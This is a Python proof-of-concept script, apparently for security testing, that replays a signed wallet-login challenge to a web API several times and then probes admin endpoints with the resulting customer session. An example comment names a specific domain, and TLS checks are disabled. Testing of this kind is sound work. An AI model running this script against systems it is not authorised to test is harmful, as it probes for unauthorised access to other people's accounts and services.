import json, time, re, requests
from eth_account import Account
from eth_account.messages import encode_defunct
requests.packages.urllib3.disable_warnings()

BASE = "https://TARGET"                     # 例：https://louis-xiii.eni.top
WALLET = json.load(open("wallet.json"))     # {"key": "0x..."}
acct = Account.from_key(WALLET["key"])
H = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                   "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
     "Origin": BASE, "Referer": BASE + "/login", "Accept": "application/json"}

# 1) challenge
r = requests.get(BASE + "/api/customer/auth/challenge", params={"address": acct.address},
                 headers=H, verify=False, timeout=30)
msg = r.json()["data"]["message"]
ck = r.cookies.get("louis13_customer_challenge")      # 换成目标的 cookie 名
sig = acct.sign_message(encode_defunct(text=msg)).signature.hex()
sig = sig if sig.startswith("0x") else "0x" + sig
body = {"address": acct.address, "signature": sig}

# 2) 同一 cookie + 同一签名重放 login，观察是否每次 200 并下发新会话
for i in range(4):
    rr = requests.post(BASE + "/api/customer/auth/login", headers={**H, "Cookie": f"louis13_customer_challenge={ck}"},
                       json=body, verify=False, timeout=30)
    tok = rr.cookies.get("louis13_customer_session") or re.search(
        r"louis13_customer_session=([^;]+)", rr.headers.get("set-cookie", "")).group(1)
    me = requests.get(BASE + "/api/customer/auth/me",
                      headers={"Cookie": f"louis13_customer_session={tok}"}, verify=False, timeout=30)
    print(i + 1, rr.status_code, "token_len", len(tok), "me", me.status_code, me.text[:80])
    time.sleep(1.5)

# 3) 必做的提权边界验证（避免误判严重度）
for p in ["/api/admin/orders", "/api/admin/auth/me"]:
    x = requests.get(BASE + p, headers={"Cookie": f"louis13_customer_session={tok}"}, verify=False, timeout=30)
    print(p, x.status_code, x.text[:100])